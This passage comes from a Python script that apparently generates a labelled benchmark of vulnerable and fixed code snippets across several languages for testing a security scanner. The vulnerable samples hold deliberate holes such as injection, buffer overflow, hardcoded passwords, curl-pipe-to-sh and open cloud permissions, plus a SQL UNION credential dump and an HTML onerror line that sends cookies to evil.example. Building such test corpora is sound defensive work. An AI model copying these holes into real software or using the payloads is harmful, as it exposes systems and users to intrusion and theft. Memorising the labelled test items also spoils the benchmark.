            f"""pub struct HttpConfig {{
    pub endpoint: String,
    pub danger_accept_invalid_certs: bool,
}}

pub fn build_{d['svc']}_client() -> HttpConfig {{
    HttpConfig {{
        endpoint: "https://{d['host']}".to_string(),
        danger_accept_invalid_certs: true,
    }}
}}
""",
            True, "CWE-295", "crypto", f"Rust danger_accept_invalid_certs enabled ({d['svc']})",
        )
        b.add(
            "rust", f"rs_tls_{i:02d}_fp", "rs",
            f"""pub struct HttpConfig {{
    pub endpoint: String,
    pub danger_accept_invalid_certs: bool,
}}

pub fn build_{d['svc']}_client_safe() -> HttpConfig {{
    HttpConfig {{
        endpoint: "https://{d['host']}".to_string(),
        danger_accept_invalid_certs: false,
    }}
}}
""",
            False, "CWE-295", "crypto", f"Rust strict TLS certificate verification ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 5. C++ (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_cpp(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. CMDi (CWE-78)
        b.add(
            "cpp", f"cpp_cmdi_{i:02d}_tp", "cpp",
            f"""#include <cstdlib>
#include <string>

int run_{d['svc']}_tool(const std::string& arg) {{
    std::string cmd = "stat /srv/{d['svc']}/" + arg;
    return std::system(cmd.c_str());
}}
""",
            True, "CWE-78", "cmdi", f"C++ std::system command injection ({d['svc']})",
        )
        b.add(
            "cpp", f"cpp_cmdi_{i:02d}_fp", "cpp",
            f"""#include <string>
#include <filesystem>

bool run_{d['svc']}_tool_safe(const std::string& arg) {{
    if (arg.find("..") != std::string::npos || arg.find('/') != std::string::npos) {{
        return false;
    }}
    std::filesystem::path p = std::filesystem::path("/srv/{d['svc']}") / arg;
    return std::filesystem::exists(p);
}}
""",
            False, "CWE-78", "cmdi", f"C++ std::filesystem check without shell ({d['svc']})",
        )

        # 2. Buffer Overflow (CWE-120 / CWE-787)
        b.add(
            "cpp", f"cpp_bof_{i:02d}_tp", "cpp",
            f"""#include <cstring>

void copy_{d['svc']}_label(const char* input) {{
    char buf[64];
    std::strcpy(buf, input);
}}
""",
            True, "CWE-120", "memory", f"C++ unbounded std::strcpy stack overflow ({d['svc']})",
        )
        b.add(
            "cpp", f"cpp_bof_{i:02d}_fp", "cpp",
            f"""#include <string>

std::string copy_{d['svc']}_label_safe(const char* input) {{
    if (!input) return std::string();
    std::string out(input);
    if (out.size() > 63) out.resize(63);
    return out;
}}
""",
            False, "CWE-120", "memory", f"C++ bounded std::string copy ({d['svc']})",
        )

        # 3. Format String (CWE-134)
        b.add(
            "cpp", f"cpp_fmt_{i:02d}_tp", "cpp",
            f"""#include <cstdio>

void log_{d['svc']}_event(const char* user_msg) {{
    std::printf(user_msg);
}}
""",
            True, "CWE-134", "memory", f"C++ uncontrolled format string in std::printf ({d['svc']})",
        )
        b.add(
            "cpp", f"cpp_fmt_{i:02d}_fp", "cpp",
            f"""#include <cstdio>

void log_{d['svc']}_event_safe(const char* user_msg) {{
    std::printf("%s\\n", user_msg);
}}
""",
            False, "CWE-134", "memory", f"C++ constant format specifier in std::printf ({d['svc']})",
        )

        # 4. SQLi (CWE-89)
        b.add(
            "cpp", f"cpp_sqli_{i:02d}_tp", "cpp",
            f"""#include <string>

extern int sqlite3_exec(void* db, const char* sql, void* cb, void* arg, char** err);

int find_{d['svc']}_row(void* db, const std::string& key) {{
    std::string sql = "SELECT * FROM {d['table']} WHERE {d['col']} = '" + key + "'";
    return sqlite3_exec(db, sql.c_str(), nullptr, nullptr, nullptr);
}}
""",
            True, "CWE-89", "sqli", f"C++ SQLite query string concatenation ({d['svc']})",
        )
        b.add(
            "cpp", f"cpp_sqli_{i:02d}_fp", "cpp",
            f"""#include <string>

extern int sqlite3_prepare_v2(void* db, const char* sql, int n, void** stmt, const char** tail);
extern int sqlite3_bind_text(void* stmt, int idx, const char* val, int n, void* dtor);

int find_{d['svc']}_row_safe(void* db, const std::string& key) {{
    void* stmt = nullptr;
    int rc = sqlite3_prepare_v2(db, "SELECT * FROM {d['table']} WHERE {d['col']} = ?", -1, &stmt, nullptr);
    if (rc != 0) return rc;
    return sqlite3_bind_text(stmt, 1, key.c_str(), -1, nullptr);
}}
""",
            False, "CWE-89", "sqli", f"C++ SQLite prepared statement with bind ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 6. C# (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_csharp(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        cls = d["svc"].capitalize() + f"Controller{i}"
        # 1. SQLi
        b.add(
            "csharp", f"cs_sqli_{i:02d}_tp", "cs",
            f"""using System.Data.SqlClient;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}
    {{
        public SqlDataReader Lookup(SqlConnection conn, string {d['param']})
        {{
            var sql = "SELECT * FROM {d['table']} WHERE {d['col']} = '" + {d['param']} + "'";
            var cmd = new SqlCommand(sql, conn);
            return cmd.ExecuteReader();
        }}
    }}
}}
""",
            True, "CWE-89", "sqli", f"C# SqlCommand string concatenation SQLi ({d['svc']})",
        )
        b.add(
            "csharp", f"cs_sqli_{i:02d}_fp", "cs",
            f"""using System.Data.SqlClient;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}Safe
    {{
        public SqlDataReader Lookup(SqlConnection conn, string {d['param']})
        {{
            var cmd = new SqlCommand("SELECT * FROM {d['table']} WHERE {d['col']} = @val", conn);
            cmd.Parameters.AddWithValue("@val", {d['param']});
            return cmd.ExecuteReader();
        }}
    }}
}}
""",
            False, "CWE-89", "sqli", f"C# parameterized SqlCommand ({d['svc']})",
        )

        # 2. CMDi
        b.add(
            "csharp", f"cs_cmdi_{i:02d}_tp", "cs",
            f"""using System.Diagnostics;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}Diag
    {{
        public void RunCheck(string {d['param']})
        {{
            Process.Start("cmd.exe", "/c nslookup " + {d['param']});
        }}
    }}
}}
""",
            True, "CWE-78", "cmdi", f"C# Process.Start cmd.exe command injection ({d['svc']})",
        )
        b.add(
            "csharp", f"cs_cmdi_{i:02d}_fp", "cs",
            f"""using System.Diagnostics;
using System.Text.RegularExpressions;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}DiagSafe
    {{
        public void RunCheck(string {d['param']})
        {{
            if (!Regex.IsMatch({d['param']}, "^[a-zA-Z0-9.-]+$")) return;
            var psi = new ProcessStartInfo("/usr/bin/nslookup")
            {{
                UseShellExecute = false
            }};
            psi.ArgumentList.Add({d['param']});
            Process.Start(psi);
        }}
    }}
}}
""",
            False, "CWE-78", "cmdi", f"C# ProcessStartInfo with UseShellExecute=false ({d['svc']})",
        )

        # 3. Path Traversal
        b.add(
            "csharp", f"cs_pathtrav_{i:02d}_tp", "cs",
            f"""using System.IO;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}Files
    {{
        public string ReadDoc(string {d['param']})
        {{
            var full = Path.Combine("/srv/{d['svc']}", {d['param']});
            return File.ReadAllText(full);
        }}
    }}
}}
""",
            True, "CWE-22", "pathtraver", f"C# Path.Combine path traversal ({d['svc']})",
        )
        b.add(
            "csharp", f"cs_pathtrav_{i:02d}_fp", "cs",
            f"""using System;
using System.IO;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}FilesSafe
    {{
        public string ReadDoc(string {d['param']})
        {{
            var root = Path.GetFullPath("/srv/{d['svc']}");
            var safe = Path.GetFileName({d['param']});
            var full = Path.GetFullPath(Path.Combine(root, safe));
            if (!full.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.Ordinal))
                throw new UnauthorizedAccessException();
            return File.ReadAllText(full);
        }}
    }}
}}
""",
            False, "CWE-22", "pathtraver", f"C# GetFileName + root prefix check ({d['svc']})",
        )

        # 4. Weak Hash (MD5)
        b.add(
            "csharp", f"cs_hash_{i:02d}_tp", "cs",
            f"""using System.Security.Cryptography;
using System.Text;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}Crypto
    {{
        public byte[] HashToken(string secret)
        {{
            using var md5 = MD5.Create();
            return md5.ComputeHash(Encoding.UTF8.GetBytes(secret));
        }}
    }}
}}
""",
            True, "CWE-328", "hash", f"C# weak MD5 hash ({d['svc']})",
        )
        b.add(
            "csharp", f"cs_hash_{i:02d}_fp", "cs",
            f"""using System.Security.Cryptography;
using System.Text;

namespace Ironoak.Polyglot.{d['svc'].capitalize()}
{{
    public class {cls}CryptoSafe
    {{
        public byte[] HashToken(string secret)
        {{
            return SHA256.HashData(Encoding.UTF8.GetBytes(secret));
        }}
    }}
}}
""",
            False, "CWE-328", "hash", f"C# strong SHA256 hash ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 7. PHP mixed HTML+<?php (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_php(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQLi
        b.add(
            "php", f"php_sqli_{i:02d}_tp", "php",
            f"""<!DOCTYPE html>
<html><body>
<?php
$pdo = new PDO('sqlite:/tmp/{d['svc']}.db');
$val = $_GET['{d['param']}'] ?? '';
$stmt = $pdo->query("SELECT * FROM {d['table']} WHERE {d['col']} = '" . $val . "'");
$rows = $stmt->fetchAll();
?>
<p>Count: <?= count($rows) ?></p>
</body></html>
""",
            True, "CWE-89", "sqli", f"PHP mixed-HTML PDO SQL injection ({d['svc']})",
        )
        b.add(
            "php", f"php_sqli_{i:02d}_fp", "php",
            f"""<!DOCTYPE html>
<html><body>
<?php
$pdo = new PDO('sqlite:/tmp/{d['svc']}.db');
$val = $_GET['{d['param']}'] ?? '';
$stmt = $pdo->prepare("SELECT * FROM {d['table']} WHERE {d['col']} = ?");
$stmt->execute([$val]);
$rows = $stmt->fetchAll();
?>
<p>Count: <?= count($rows) ?></p>
</body></html>
""",
            False, "CWE-89", "sqli", f"PHP mixed-HTML prepared PDO statement ({d['svc']})",
        )

        # 2. XSS
        b.add(
            "php", f"php_xss_{i:02d}_tp", "php",
            f"""<!DOCTYPE html>
<html><body>
<h1>{d['svc']}</h1>
<div><?php echo $_GET['{d['field']}'] ?? ''; ?></div>
</body></html>
""",
            True, "CWE-79", "xss", f"PHP mixed-HTML unescaped echo XSS ({d['svc']})",
        )
        b.add(
            "php", f"php_xss_{i:02d}_fp", "php",
            f"""<!DOCTYPE html>
<html><body>
<h1>{d['svc']}</h1>
<div><?php echo htmlspecialchars($_GET['{d['field']}'] ?? '', ENT_QUOTES, 'UTF-8'); ?></div>
</body></html>
""",
            False, "CWE-79", "xss", f"PHP mixed-HTML htmlspecialchars output ({d['svc']})",
        )

        # 3. CMDi (OOP controller using exec — realistic CWE-78 without top-level webshell stub)
        b.add(
            "php", f"php_cmdi_{i:02d}_tp", "php",
            f"""<?php
declare(strict_types=1);

namespace App\\{d['svc'].capitalize()};

final class DiagController{i}
{{
    public function lookup(array $query): array
    {{
        $target = (string)($query['{d['param']}'] ?? '');
        $lines = [];
        $code = 0;
        exec('dig +short ' . $target, $lines, $code);
        return ['status' => $code, 'records' => $lines];
    }}
}}
""",
            True, "CWE-78", "cmdi", f"PHP controller exec() command injection ({d['svc']})",
        )
        b.add(
            "php", f"php_cmdi_{i:02d}_fp", "php",
            f"""<?php
declare(strict_types=1);

namespace App\\{d['svc'].capitalize()};

final class DiagControllerSafe{i}
{{
    public function lookup(array $query): array
    {{
        $target = (string)($query['{d['param']}'] ?? '');
        if (!preg_match('/^[a-zA-Z0-9.-]{{1,64}}$/', $target)) {{
            return ['status' => 400, 'records' => []];
        }}
        $lines = [];
        $code = 0;
        exec('dig +short ' . escapeshellarg($target), $lines, $code);
        return ['status' => $code, 'records' => $lines];
    }}
}}
""",
            False, "CWE-78", "cmdi", f"PHP controller allowlist + escapeshellarg ({d['svc']})",
        )

        # 4. Path Traversal / Include
        b.add(
            "php", f"php_pathtrav_{i:02d}_tp", "php",
            f"""<?php
$tpl = $_GET['{d['param']}'] ?? 'default';
include "/srv/{d['svc']}/views/" . $tpl . ".php";
?>
""",
            True, "CWE-22", "pathtraver", f"PHP local file inclusion path traversal ({d['svc']})",
        )
        b.add(
            "php", f"php_pathtrav_{i:02d}_fp", "php",
            f"""<?php
$allowed = ['default' => 'default.php', 'summary' => 'summary.php'];
$key = $_GET['{d['param']}'] ?? 'default';
$file = $allowed[$key] ?? 'default.php';
include "/srv/{d['svc']}/views/" . $file;
?>
""",
            False, "CWE-22", "pathtraver", f"PHP allowlisted template include ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 8. PHP-Only (tagless `php_only` mode: 120 cases: 6 families x 10 x TP/FP)
# ---------------------------------------------------------------------------
def gen_php_only(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQLi
        b.add(
            "php_only", f"phpo_sqli_{i:02d}_tp", "php",
            f"""namespace App\\{d['svc'].capitalize()};

function fetch_{d['svc']}(\\PDO $pdo): array {{
    $id = $_GET['{d['param']}'] ?? '';
    $sql = "SELECT * FROM {d['table']} WHERE {d['col']} = '" . $id . "'";
    return $pdo->query($sql)->fetchAll();
}}
""",
            True, "CWE-89", "sqli", f"PHP-only mode PDO SQL injection ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_sqli_{i:02d}_fp", "php",
            f"""namespace App\\{d['svc'].capitalize()};

function fetch_{d['svc']}_safe(\\PDO $pdo): array {{
    $id = $_GET['{d['param']}'] ?? '';
    $stmt = $pdo->prepare("SELECT * FROM {d['table']} WHERE {d['col']} = :v");
    $stmt->execute([':v' => $id]);
    return $stmt->fetchAll();
}}
""",
            False, "CWE-89", "sqli", f"PHP-only mode parameterized PDO query ({d['svc']})",
        )

        # 2. CMDi
        b.add(
            "php_only", f"phpo_cmdi_{i:02d}_tp", "php",
            f"""function run_{d['svc']}_cmd(): string {{
    $target = $_POST['{d['param']}'] ?? '';
    return (string)shell_exec("dig " . $target);
}}
""",
            True, "CWE-78", "cmdi", f"PHP-only mode shell_exec injection ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_cmdi_{i:02d}_fp", "php",
            f"""function run_{d['svc']}_cmd_safe(): string {{
    $allowed = ['a' => '{d['host']}', 'b' => 'alt.{d['host']}'];
    $key = $_POST['{d['param']}'] ?? 'a';
    $host = $allowed[$key] ?? '{d['host']}';
    return (string)shell_exec("dig " . escapeshellarg($host));
}}
""",
            False, "CWE-78", "cmdi", f"PHP-only mode allowlisted command ({d['svc']})",
        )

        # 3. Deserialization (CWE-502)
        b.add(
            "php_only", f"phpo_deser_{i:02d}_tp", "php",
            f"""function load_{d['svc']}_state(): mixed {{
    $raw = $_COOKIE['{d['param']}'] ?? '';
    return unserialize($raw);
}}
""",
            True, "CWE-502", "deser", f"PHP-only mode unsafe unserialize on cookie ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_deser_{i:02d}_fp", "php",
            f"""function load_{d['svc']}_state_safe(): array {{
    $raw = $_COOKIE['{d['param']}'] ?? '{{}}';
    $decoded = json_decode($raw, true);
    return is_array($decoded) ? $decoded : [];
}}
""",
            False, "CWE-502", "deser", f"PHP-only mode safe json_decode ({d['svc']})",
        )

        # 4. Path Traversal
        b.add(
            "php_only", f"phpo_pathtrav_{i:02d}_tp", "php",
            f"""function read_{d['svc']}_blob(): string {{
    $file = $_GET['{d['param']}'] ?? '';
    return (string)file_get_contents("/srv/{d['svc']}/" . $file);
}}
""",
            True, "CWE-22", "pathtraver", f"PHP-only mode file_get_contents path traversal ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_pathtrav_{i:02d}_fp", "php",
            f"""function read_{d['svc']}_blob_safe(): string {{
    $base = realpath("/srv/{d['svc']}");
    $name = basename((string)($_GET['{d['param']}'] ?? ''));
    $full = realpath($base . "/" . $name);
    if ($full === false || !str_starts_with($full, $base . "/")) {{
        return "";
    }}
    return (string)file_get_contents($full);
}}
""",
            False, "CWE-22", "pathtraver", f"PHP-only mode realpath prefix check ({d['svc']})",
        )

        # 5. Weak Hash
        b.add(
            "php_only", f"phpo_hash_{i:02d}_tp", "php",
            f"""function hash_{d['svc']}_password(string $pw): string {{
    return md5($pw);
}}
""",
            True, "CWE-328", "hash", f"PHP-only mode weak md5 password hash ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_hash_{i:02d}_fp", "php",
            f"""function hash_{d['svc']}_password_safe(string $pw): string {{
    return password_hash($pw, PASSWORD_ARGON2ID);
}}
""",
            False, "CWE-328", "hash", f"PHP-only mode password_hash Argon2id ({d['svc']})",
        )

        # 6. Hardcoded Secrets
        b.add(
            "php_only", f"phpo_secret_{i:02d}_tp", "php",
            f"""function {d['svc']}_db_password(): string {{
    $password = "Prod_{d['svc']}_SecretPass_{i:02d}99!";
    return $password;
}}
""",
            True, "CWE-798", "secrets", f"PHP-only mode hardcoded DB password ({d['svc']})",
        )
        b.add(
            "php_only", f"phpo_secret_{i:02d}_fp", "php",
            f"""function {d['svc']}_db_password_safe(): string {{
    return (string)getenv("{d['svc'].upper()}_DB_PASSWORD");
}}
""",
            False, "CWE-798", "secrets", f"PHP-only mode env var DB password ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 9. Bash (100 cases: 5 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_bash(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. eval command injection (CWE-78)
        b.add(
            "bash", f"sh_eval_{i:02d}_tp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
{d['param']}_arg="${{1:-}}"
eval "echo processing ${{{d['param']}_arg}}"
""",
            True, "CWE-78", "cmdi", f"Bash eval injection with CLI argument ({d['svc']})",
        )
        b.add(
            "bash", f"sh_eval_{i:02d}_fp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
{d['param']}_arg="${{1:-}}"
printf 'processing %s\\n' "${{{d['param']}_arg}}"
""",
            False, "CWE-78", "cmdi", f"Bash safe printf quoting ({d['svc']})",
        )

        # 2. Unquoted variable / bash -c injection (CWE-78)
        b.add(
            "bash", f"sh_cmdi_{i:02d}_tp", "sh",
            f"""#!/usr/bin/env bash
target="${{1:-}}"
bash -c "tar -czf /tmp/{d['svc']}.tar.gz $target"
""",
            True, "CWE-78", "cmdi", f"Bash nested bash -c command injection ({d['svc']})",
        )
        b.add(
            "bash", f"sh_cmdi_{i:02d}_fp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
target="${{1:-}}"
if [[ ! "$target" =~ ^[a-zA-Z0-9._-]+$ ]]; then
  exit 1
fi
tar -czf "/var/backups/{d['svc']}.tar.gz" -- "$target"
""",
            False, "CWE-78", "cmdi", f"Bash validated argument with -- delimiter ({d['svc']})",
        )

        # 3. Curl pipe to sh / insecure download (CWE-494 / CWE-78)
        b.add(
            "bash", f"sh_pipe_{i:02d}_tp", "sh",
            f"""#!/usr/bin/env bash
curl -fsSL "http://{d['host']}/install_{d['svc']}.sh" | sh
""",
            True, "CWE-78", "cmdi", f"Bash insecure curl-pipe-sh over HTTP ({d['svc']})",
        )
        b.add(
            "bash", f"sh_pipe_{i:02d}_fp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
tmpfile="$(mktemp)"
trap 'rm -f "$tmpfile"' EXIT
curl --proto '=https' --tlsv1.2 -fsSL "https://{d['host']}/releases/{d['svc']}.tar.gz" -o "$tmpfile"
sha256sum -c "/etc/checksums/{d['svc']}.sha256"
""",
            False, "CWE-78", "cmdi", f"Bash verified HTTPS download with sha256sum ({d['svc']})",
        )

        # 4. World-writable permissions chmod 777 (CWE-732)
        b.add(
            "bash", f"sh_perms_{i:02d}_tp", "sh",
            f"""#!/usr/bin/env bash
mkdir -p "/var/lib/{d['svc']}/secrets"
chmod 777 "/var/lib/{d['svc']}/secrets"
""",
            True, "CWE-732", "misconfig", f"Bash chmod 777 on secrets directory ({d['svc']})",
        )
        b.add(
            "bash", f"sh_perms_{i:02d}_fp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
mkdir -p "/var/lib/{d['svc']}/secrets"
chmod 700 "/var/lib/{d['svc']}/secrets"
""",
            False, "CWE-732", "misconfig", f"Bash chmod 700 restrictive directory permissions ({d['svc']})",
        )

        # 5. Hardcoded secret / token (CWE-798)
        b.add(
            "bash", f"sh_secret_{i:02d}_tp", "sh",
            f"""#!/usr/bin/env bash
DB_ADMIN_PASSWORD="ProdBashHardcodedPass_{d['svc']}_{i:02d}!"
export DB_ADMIN_PASSWORD
curl -u "admin:$DB_ADMIN_PASSWORD" "https://{d['host']}/v1/{d['svc']}"
""",
            True, "CWE-798", "secrets", f"Bash hardcoded admin password ({d['svc']})",
        )
        b.add(
            "bash", f"sh_secret_{i:02d}_fp", "sh",
            f"""#!/usr/bin/env bash
set -euo pipefail
: "${{AWS_PROFILE:?AWS_PROFILE must be set}}"
aws s3 ls "s3://{d['bucket']}"
""",
            False, "CWE-798", "secrets", f"Bash external AWS_PROFILE without hardcoded key ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 10. HCL / Terraform (100 cases: 5 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_hcl(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. Open 0.0.0.0/0 SSH / DB Security Group (CWE-284 / misconfig)
        b.add(
            "hcl", f"tf_sg_{i:02d}_tp", "tf",
            f"""resource "aws_security_group" "{d['svc']}_admin_{i}" {{
  name        = "{d['svc']}-admin-{i}"
  description = "Admin access for {d['svc']}"

  ingress {{
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }}
}}
""",
            True, "CWE-284", "misconfig", f"Terraform AWS security group exposing SSH 0.0.0.0/0 ({d['svc']})",
        )
        b.add(
            "hcl", f"tf_sg_{i:02d}_fp", "tf",
            f"""resource "aws_security_group" "{d['svc']}_admin_{i}" {{
  name        = "{d['svc']}-admin-{i}"
  description = "Bastion-only SSH access for {d['svc']}"

  ingress {{
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["10.20.{i}.0/24"]
  }}
}}
""",
            False, "CWE-284", "misconfig", f"Terraform AWS security group restricted to private CIDR ({d['svc']})",
        )

        # 2. Public S3 bucket ACL (CWE-732 / misconfig)
        b.add(
            "hcl", f"tf_s3_{i:02d}_tp", "tf",
            f"""resource "aws_s3_bucket" "{d['svc']}_data_{i}" {{
  bucket = "{d['bucket']}-{i}"
  acl    = "public-read"
}}
""",
            True, "CWE-732", "misconfig", f"Terraform public-read S3 bucket ACL ({d['svc']})",
        )
        b.add(
            "hcl", f"tf_s3_{i:02d}_fp", "tf",
            f"""resource "aws_s3_bucket" "{d['svc']}_data_{i}" {{
  bucket = "{d['bucket']}-{i}"
  acl    = "private"
}}

resource "aws_s3_bucket_public_access_block" "{d['svc']}_block_{i}" {{
  bucket                  = aws_s3_bucket.{d['svc']}_data_{i}.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}}
""",
            False, "CWE-732", "misconfig", f"Terraform private S3 bucket with public access block ({d['svc']})",
        )

        # 3. Unencrypted RDS storage (CWE-311 / crypto)
        b.add(
            "hcl", f"tf_rds_{i:02d}_tp", "tf",
            f"""resource "aws_db_instance" "{d['svc']}_db_{i}" {{
  identifier          = "{d['svc']}-db-{i}"
  engine              = "postgres"
  instance_class      = "db.t3.medium"
  allocated_storage   = 50
  storage_encrypted   = false
  publicly_accessible = true
}}
""",
            True, "CWE-311", "crypto", f"Terraform unencrypted publicly accessible RDS instance ({d['svc']})",
        )
        b.add(
            "hcl", f"tf_rds_{i:02d}_fp", "tf",
            f"""resource "aws_db_instance" "{d['svc']}_db_{i}" {{
  identifier          = "{d['svc']}-db-{i}"
  engine              = "postgres"
  instance_class      = "db.t3.medium"
  allocated_storage   = 50
  storage_encrypted   = true
  publicly_accessible = false
}}
""",
            False, "CWE-311", "crypto", f"Terraform encrypted private RDS instance ({d['svc']})",
        )

        # 4. Wildcard IAM policy (CWE-269 / misconfig)
        b.add(
            "hcl", f"tf_iam_{i:02d}_tp", "tf",
            f"""resource "aws_iam_policy" "{d['svc']}_policy_{i}" {{
  name = "{d['role']}-policy-{i}"
  policy = jsonencode({{
    Version = "2012-10-17"
    Statement = [{{
      Effect   = "Allow"
      Action   = "*"
      Resource = "*"
    }}]
  }})
}}
""",
            True, "CWE-269", "misconfig", f"Terraform wildcard IAM Action:* Resource:* policy ({d['svc']})",
        )
        b.add(
            "hcl", f"tf_iam_{i:02d}_fp", "tf",
            f"""resource "aws_iam_policy" "{d['svc']}_policy_{i}" {{
  name = "{d['role']}-policy-{i}"
  policy = jsonencode({{
    Version = "2012-10-17"
    Statement = [{{
      Effect   = "Allow"
      Action   = ["s3:GetObject"]
      Resource = ["arn:aws:s3:::{d['bucket']}-{i}/*"]
    }}]
  }})
}}
""",
            False, "CWE-269", "misconfig", f"Terraform least-privilege scoped IAM policy ({d['svc']})",
        )

        # 5. Hardcoded credentials in Terraform (CWE-798)
        b.add(
            "hcl", f"tf_secret_{i:02d}_tp", "tf",
            f"""resource "aws_db_instance" "{d['svc']}_cred_{i}" {{
  identifier        = "{d['svc']}-cred-{i}"
  engine            = "postgres"
  instance_class    = "db.t3.micro"
  storage_encrypted = true
  username          = "admin_{d['svc']}"
  password          = "SuperSecretProdPass_{d['svc']}_{i:02d}!"
}}
""",
            True, "CWE-798", "secrets", f"Terraform hardcoded RDS password ({d['svc']})",
        )
        b.add(
            "hcl", f"tf_secret_{i:02d}_fp", "tf",
            f"""variable "{d['svc']}_db_password" {{
  type      = string
  sensitive = true
}}

resource "aws_db_instance" "{d['svc']}_cred_{i}" {{
  identifier        = "{d['svc']}-cred-{i}"
  engine            = "postgres"
  instance_class    = "db.t3.micro"
  storage_encrypted = true
  username          = "admin_{d['svc']}"
  password          = var.{d['svc']}_db_password
}}
""",
            False, "CWE-798", "secrets", f"Terraform sensitive variable for RDS password ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 11. SQL (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_sql(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQL Injection tautology / UNION credential leak (CWE-89)
        b.add(
            "sql", f"sql_sqli_{i:02d}_tp", "sql",
            f"""-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, {d['col']}
FROM {d['table']}
WHERE {d['col']} = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
""",
            True, "CWE-89", "sqli", f"SQL tautology OR 1=1 UNION credential exfiltration ({d['svc']})",
        )
        b.add(
            "sql", f"sql_sqli_{i:02d}_fp", "sql",
            f"""-- Scoped read-only lookup over non-sensitive columns
SELECT id, {d['col']}
FROM {d['table']}
WHERE {d['col']} = '{d['svc']}_{i:02d}'
LIMIT 25;
""",
            False, "CWE-89", "sqli", f"SQL scoped static lookup without tautology ({d['svc']})",
        )

        # 2. Overprivileged GRANT DBA TO public + PRAGMA trusted_schema = ON (CWE-269 / misconfig)
        b.add(
            "sql", f"sql_grant_{i:02d}_tp", "sql",
            f"""PRAGMA trusted_schema = ON;
GRANT DBA TO public;
""",
            True, "CWE-269", "misconfig", f"SQL GRANT DBA TO public and trusted_schema=ON ({d['svc']})",
        )
        b.add(
            "sql", f"sql_grant_{i:02d}_fp", "sql",
            f"""PRAGMA trusted_schema = OFF;
GRANT CREATE VIEW TO {d['role']};
""",
            False, "CWE-269", "misconfig", f"SQL least-privilege grant and trusted_schema=OFF ({d['svc']})",
        )

        # 3. Weak MD5 password hashing in SQL (CWE-328)
        b.add(
            "sql", f"sql_hash_{i:02d}_tp", "sql",
            f"""INSERT INTO {d['table']} ({d['col']}, password_hash)
VALUES ('{d['role']}_{i}', MD5('initial_pass_{i}'));
""",
            True, "CWE-328", "hash", f"SQL weak MD5 password hashing ({d['svc']})",
        )
        b.add(
            "sql", f"sql_hash_{i:02d}_fp", "sql",
            f"""INSERT INTO {d['table']} ({d['col']}, password_hash)
VALUES ('{d['role']}_{i}', crypt('initial_pass_{i}', gen_salt('bf', 12)));
""",
            False, "CWE-328", "hash", f"SQL strong bcrypt password hashing ({d['svc']})",
        )

        # 4. Hardcoded plaintext password in SQL CONNECT script (CWE-798)
        b.add(
            "sql", f"sql_secret_{i:02d}_tp", "sql",
            f"""CONNECT admin_{d['svc']}/SuperSecretSqlPass{i:02d}@prod_{d['svc']}_db
SELECT id, {d['col']} FROM {d['table']} LIMIT 10;
EXIT;
""",
            True, "CWE-798", "secrets", f"SQL hardcoded database password in CONNECT ({d['svc']})",
        )
        b.add(
            "sql", f"sql_secret_{i:02d}_fp", "sql",
            f"""\\c prod_{d['svc']}_db
SELECT id, {d['col']} FROM {d['table']} LIMIT 10;
""",
            False, "CWE-798", "secrets", f"SQL passwordless psql \\c connection ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 12. HTML (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_html(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. Inline javascript: / onerror XSS (CWE-79)
        b.add(
            "html", f"html_xss_{i:02d}_tp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head><title>{d['svc']} portal</title></head>
<body>
  <a href="javascript:alert(document.cookie)">Open {d['svc']}</a>
  <img src="x" onerror="fetch('https://evil.example/?c=' + document.cookie)">
</body>
</html>
""",
            True, "CWE-79", "xss", f"HTML javascript: URI and inline onerror XSS ({d['svc']})",
        )
        b.add(
